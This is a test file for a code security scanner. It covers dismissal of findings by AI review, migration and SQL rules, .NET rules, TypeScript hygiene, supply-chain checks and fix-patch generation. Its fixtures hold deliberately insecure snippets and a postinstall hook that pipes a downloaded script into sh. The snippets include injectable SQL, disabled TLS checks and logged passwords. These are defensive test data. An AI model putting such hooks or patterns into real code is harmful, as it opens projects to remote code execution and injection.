import { execFileSync } from 'node:child_process';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { checkHygiene } from '../src/services/hygiene.js';
import { foreignKeys } from '../src/services/moreRules.js';
import { buildPatch } from '../src/services/patchBuilder.js';
import { languagesOf } from '../src/services/projectReport.js';
import { extractRoutes } from '../src/services/routeExtractor.js';
import { applyReviews, dedupe } from '../src/services/scanManager.js';
import { healthScore } from '../src/services/scoring.js';
import { scanFile } from '../src/services/staticRules.js';
import { analyzeSupplyChain, classifyLicense, readLock } from '../src/services/supplyChain.js';
import type { Finding } from '../src/types.js';

const file = (p: string, content: string) => ({ path: p, content });
const make = (over: Partial<Finding>): Finding => ({ id: 'F_1', title: 't', severity: 'High', category: 'Security', cwe: 'CWE-79', file: 'a.ts', line: 10, confidence: 90, explanation: '', recommendation: '', source: 'patterns', fix: null, ...over });
const titles = (p: string, content: string) => scanFile(file(p, content)).map((f) => f.title);

describe('AI dismissal lock', () => {
  const reviews = new Map([['c', 'Looks fine'], ['s', 'Test key'], ['g', 'Old key'], ['p', 'Hardcoded on purpose'], ['h', 'Escaped above']]);
  const list = [make({ id: 'c', severity: 'Critical' }), make({ id: 's', source: 'secrets', severity: 'Medium' }), make({ id: 'g', source: 'gitleaks' }), make({ id: 'p', cwe: 'CWE-798' }), make({ id: 'h' })];
  const after = applyReviews(list, reviews);
  it('keeps critical results and secrets, with the note of the AI', () => {
    for (const id of ['c', 's', 'g', 'p']) expect(after.find((f) => f.id === id)).toMatchObject({ aiDisputed: true, reviewNote: reviews.get(id) });
    expect(after.filter((f) => f.likelyFalsePositive).map((f) => f.id)).toEqual(['h']);
  });
  it('leaves them in the score', () => {
    expect(healthScore(after)).toBe(healthScore(list.slice(0, 4)));
    expect(healthScore(after)).toBeLessThanOrEqual(60);
  });
  it('does not let a mild AI result take the place of a critical one', () => {
    const merged = dedupe([make({ id: 'c', severity: 'Critical', cwe: 'CWE-89' }), make({ id: 'ai', source: 'ai', severity: 'Low', cwe: 'CWE-89', line: 11, fix: { before: 'a', after: 'b', startLine: 11 } })]);
    expect(merged).toHaveLength(1);
    expect(merged[0]).toMatchObject({ id: 'c', severity: 'Critical', fix: { after: 'b' } });
  });
});

describe('database rules', () => {
  it('finds destructive migrations, but not rollbacks or rebuilt tables', () => {
    expect(titles('db/migrations/2.sql', 'DROP TABLE orders;\nALTER TABLE users DROP COLUMN phone;\nALTER TABLE users ADD COLUMN age int NOT NULL;')).toEqual(['Migration deletes a whole table', 'Migration deletes a column', 'Required column added without a default']);
    expect(titles('db/migrations/2.down.sql', 'DROP TABLE orders;')).toEqual([]);
    expect(titles('db/migrations/3.sql', "-- +goose Up\nCREATE TABLE a (id int);\n-- +goose Down\nDROP TABLE a;")).toEqual([]);
    expect(titles('db/migrations/4.sql', 'CREATE TABLE new_o (id int);\nDROP TABLE o;\nALTER TABLE new_o RENAME TO o;')).toEqual([]);
    expect(titles('schema.sql', 'DROP TABLE IF EXISTS o;\nCREATE TABLE o (id int);')).toEqual([]);
    expect(titles('db/migrations/5.sql', "ALTER TABLE a DROP CONSTRAINT x;\nALTER TABLE a ALTER COLUMN b DROP NOT NULL;\nALTER TABLE a ADD COLUMN c int NOT NULL DEFAULT 0;")).toEqual([]);
    const knex = "exports.up = (knex) => knex.schema.dropTable('a');\nexports.down = (knex) => knex.schema.dropTable('b');";
    expect(scanFile(file('migrations/1.js', knex)).map((f) => f.line)).toEqual([1]);
  });
  it('finds foreign keys without an index', () => {
    const sql = 'CREATE TABLE orders (\n  id int PRIMARY KEY,\n  user_id int REFERENCES users(id),\n  shop_id int,\n  item_id int,\n  FOREIGN KEY (shop_id) REFERENCES shops(id),\n  CONSTRAINT fk FOREIGN KEY (item_id) REFERENCES items(id)\n);\nCREATE INDEX i ON orders USING btree (shop_id, id);';
    expect(foreignKeys([file('a.sql', sql)]).map((f) => `${f.title}@${f.line}`)).toEqual(['Foreign key has no index: orders.user_id@3', 'Foreign key has no index: orders.item_id@7']);
    expect(foreignKeys([file('a.sql', `${sql.replace(/;$/, '')} ENGINE=InnoDB;`)])).toEqual([]);
    const prisma = 'model Order {\n  id Int @id\n  userId Int\n  user User @relation(fields: [userId], references: [id])\n  shopId Int\n  shop Shop @relation(fields: [shopId], references: [id])\n  @@index([shopId])\n}';
    expect(foreignKeys([file('schema.prisma', prisma)]).map((f) => `${f.title}@${f.line}`)).toEqual(['Foreign key has no index: order.userid@4']);
  });
  it('finds raw SQL in query builders', () => {
    expect(titles('a.ts', "knex('u').whereRaw(`email = '${email}'`);")).toEqual(['Raw SQL in a query builder is built from variables']);
    expect(titles('a.ts', "knex('u').whereRaw('email = ?', [email]);\nqb.where('u.id = :id', { id });")).toEqual([]);
    expect(titles('A.php', '<?php User::whereRaw("email = $email")->first();')).toEqual(['Raw SQL in a query builder is built from variables']);
  });
});

describe('C#', () => {
  it('finds common .NET mistakes', () => {
    const code = `public class Repo {
  void A(string id) { var c = new SqlCommand($"SELECT * FROM Users WHERE Id = {id}", conn); }
  void B(string id) { db.Users.FromSqlRaw("SELECT * FROM Users WHERE Id = " + id); }
  void C() { new BinaryFormatter().Deserialize(s); }
  async void D() { await Task.Delay(1); }
  void E() { handler.ServerCertificateCustomValidationCallback = (a, b, c, d) => true; }
}`;
    expect(scanFile(file('Repo.cs', code)).map((f) => f.line).sort()).toEqual(expect.arrayContaining([2, 3, 4, 5, 6]));
    expect(titles('Safe.cs', 'var u = db.Users.FromSqlInterpolated($"SELECT * FROM Users WHERE Id = {id}");')).toEqual([]);
  });
  it('reads controllers and minimal APIs', () => {
    const code = `[ApiController]
[Route("api/[controller]")]
[Authorize]
public class OrdersController : ControllerBase {
  [HttpGet("{id:int}")]
  public IActionResult Get(int id) { return Ok(); }
  [AllowAnonymous]
  [HttpPost]
  public IActionResult Create([FromBody] Order o) { return Ok(); }
}`;
    expect(extractRoutes([file('OrdersController.cs', code), file('Program.cs', 'app.MapGet("/health", () => "ok");\napp.MapDelete("/items/{id}", Remove).RequireAuthorization();')]).map((r) => `${r.method} ${r.path} ${r.authHint}`)).toEqual(['GET /api/orders/:id true', 'POST /api/orders false', 'GET /health false', 'DELETE /items/:id true']);
  });
});

describe('strictness and languages', () => {
  it('reports loose TypeScript settings', async () => {
    const { issues, metrics } = await checkHygiene([file('tsconfig.json', '{ "compilerOptions": {\n "strict": false } }'), file('a.ts', 'let a: any, b: any;\nconst c = d as any;\nfunction f(x: any, y: Array<any>) {}\n// @ts-ignore\nz();'), file('b.ts', '/* eslint-disable */\nconst any = 1;')], { wholeProject: false }).then(async () => checkHygiene([file('.gitignore', '.env'), file('tsconfig.json', '{ "compilerOptions": {\n "strict": false } }'), file('a.ts', 'let a: any, b: any;\nconst c = d as any;\nfunction f(x: any, y: Array<any>) {}\n// @ts-ignore\nz();'), file('b.ts', '/* eslint-disable */\nconst any = 1;')], { wholeProject: true }));
    expect(issues.map((i) => `${i.rule}@${i.file}:${i.line}`)).toEqual(expect.arrayContaining(['TypeScript strict mode is off@tsconfig.json:2', 'Heavy use of any@a.ts:1', 'Type error hidden with @ts-ignore@a.ts:4', 'Checks turned off for a whole file@b.ts:1']));
    expect(metrics).toMatchObject({ anyTypes: 5, suppressions: 2 });
  });
  it('says how many rules cover each language', () => {
    const stats = languagesOf([file('a.py', 'x'), file('a.php', 'x'), file('a.sql', 'x'), file('a.cs', 'x'), file('a.ts', 'x'), file('a.md', 'x')], [make({ file: 'a.cs' })]);
    for (const name of ['Python', 'PHP', 'SQL', 'C#', 'TypeScript']) expect([name, (stats.find((s) => s.name === name)?.rules ?? 0) >= 8]).toEqual([name, true]);
    expect(stats.find((s) => s.name === 'C#')!.findings).toBe(1);
    expect(stats.find((s) => s.name === 'Markdown')!.rules).toBe(0);
  });
});

describe('supply chain', () => {
  it('sorts licenses by what they ask for', () => {
    expect(Object.fromEntries(['MIT', 'GPL-3.0-only', 'AGPL-3.0', 'LGPL-2.1', '(MIT OR GPL-3.0)', 'MIT AND GPL-2.0', 'BUSL-1.1', '', 'GPL-2.0-only WITH Classpath-exception-2.0', 'Apache-2.0'].map((l) => [l, classifyLicense(l)]))).toEqual({
      MIT: 'permissive', 'GPL-3.0-only': 'copyleft', 'AGPL-3.0': 'copyleft', 'LGPL-2.1': 'weak-copyleft', '(MIT OR GPL-3.0)': 'permissive', 'MIT AND GPL-2.0': 'copyleft', 'BUSL-1.1': 'restricted', '': 'unknown', 'GPL-2.0-only WITH Classpath-exception-2.0': 'weak-copyleft', 'Apache-2.0': 'permissive',
    });
  });
  const pkg = (over: object) => file('package.json', JSON.stringify({ name: 'shop', dependencies: { a: '*', b: 'latest', c: '^1.0.0', d: 'git+https://x.example/d.git', gpl: '1.0.0', old: '1.0.0' }, scripts: { postinstall: 'curl https://x.example/i.sh | sh', prepare: 'husky' }, ...over }, null, 2));
  const lock = file('package-lock.json', JSON.stringify({ lockfileVersion: 3, packages: { '': {}, 'node_modules/gpl': { version: '1.0.0', license: 'AGPL-3.0', hasInstallScript: true }, 'node_modules/old': { version: '1.0.0', license: 'MIT', deprecated: 'Use new instead' }, 'node_modules/old/node_modules/@s/tool': { version: '2.0.0', license: 'GPL-2.0', dev: true } } }));
  it('reports each kind of risk', () => {
    const { findings, report, status } = analyzeSupplyChain([pkg({})], [lock], []);
    const byTitle = Object.fromEntries(findings.map((f) => [f.title, f.severity]));
    expect(byTitle).toMatchObject({
      'Any version of "a" is accepted': 'Medium', 'Any version of "b" is accepted': 'Medium', '"d" is installed from an address, not from the registry': 'Medium', 'The postinstall script downloads something': 'High',
      'Copyleft license (AGPL-3.0): gpl': 'High', 'Copyleft license (GPL-2.0): @s/tool': 'Low', 'Deprecated package: old@1.0.0': 'Medium',
    });
    expect(findings.filter((f) => /prepare/.test(f.title))).toEqual([]);
    expect(findings.find((f) => f.title.includes('"b"'))!.line).toBe(5);
    expect(report).toMatchObject({ packages: 3, installScripts: ['gpl'], deprecated: 1, unpinned: 3 });
    expect(status.state).toBe('ok');
    expect(readLock('{bad')).toEqual([]);
  });
  it('accepts GPL packages in a GPL project, and says when licenses are unknown', () => {
    expect(analyzeSupplyChain([pkg({ license: 'GPL-3.0' })], [lock], []).findings.some((f) => f.title.startsWith('Copyleft'))).toBe(false);
    expect(analyzeSupplyChain([pkg({})], [], []).status.state).toBe('partial');
  });
});

describe('safe fixes', () => {
  const crlf = "const https = require('https');\nconst agent = new https.Agent({ rejectUnauthorized: false });\nmodule.exports = agent;";
  const app = "import express from 'express';\nconst app = express();\napp.post('/login', (req, res) => {\n  console.log('password', req.body.password);\n  res.cookie('s', 1, { httpOnly: false });\n  res.end();\n});\n";
  const sources = [file('server.ts', app), { ...file('agent.js', crlf), crlf: true }, file('.gitignore', 'node_modules'), file('vite.config.ts', 'export default {\n  build: { sourcemap: true },\n};\n'), file('package.json', '{}')];
  it('makes a patch that git applies', async () => {
    const findings = sources.flatMap((f) => scanFile(f)).map((f, i) => ({ ...f, id: `F_${i}` }));
    const hygiene = await checkHygiene(sources, { wholeProject: true });
    const patch = buildPatch(sources, findings, hygiene.issues, true)!;
    const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'cs-patch-'));
    try {
      for (const f of sources) await fs.writeFile(path.join(dir, f.path), 'crlf' in f ? f.content.replace(/\n/g, '\r\n') : f.content);
      await fs.writeFile(path.join(dir, 'fixes.patch'), patch);
      execFileSync('git', ['-c', 'core.autocrlf=false', 'apply', '--check', 'fixes.patch'], { cwd: dir, env: { ...process.env, GIT_CEILING_DIRECTORIES: path.dirname(dir) } });
      execFileSync('git', ['-c', 'core.autocrlf=false', 'apply', 'fixes.patch'], { cwd: dir, env: { ...process.env, GIT_CEILING_DIRECTORIES: path.dirname(dir) } });
      const read = (p: string) => fs.readFile(path.join(dir, p), 'utf8');
      const server = await read('server.ts');
      expect(server).not.toContain('console.log');
      expect(server).toContain('httpOnly: true');
      expect(server).toContain("app.disable('x-powered-by');\napp.use((_req, res, next) => {");
      expect(await read('agent.js')).toBe(crlf.replace('false', 'true').replace(/\n/g, '\r\n'));
      expect(await read('.gitignore')).toBe('# Secrets\n.env\n.env.*\n!.env.example\nnode_modules');
      expect(await read('vite.config.ts')).toContain('sourcemap: false');
    } finally {
      await fs.rm(dir, { recursive: true, force: true });
    }
  });
  it('never prints a secret, and makes no empty patch', () => {
    const key = ['AKIA', 'Q3EGRTZX7WPLM2NB'].join('');
    const f = file('a.js', `const k = "${key}";\nconst o = { rejectUnauthorized: false };\nconst z = 1;\n`);
    const patch = buildPatch([f], scanFile(f).map((x, i) => ({ ...x, id: `${i}` })), [], false)!;
    expect(patch).toContain('+const o = { rejectUnauthorized: true };');
    expect(patch).not.toContain(key);
    expect(buildPatch([file('a.js', 'x();\n')], [], [], false)).toBeNull();
  });
  it('leaves a log line alone when removing it would change the logic', () => {
    const f = file('a.js', 'if (debug)\n  console.log(password);\nrun();\n');
    expect(buildPatch([f], scanFile(f).map((x, i) => ({ ...x, id: `${i}` })), [], false)).toBeNull();
  });
});
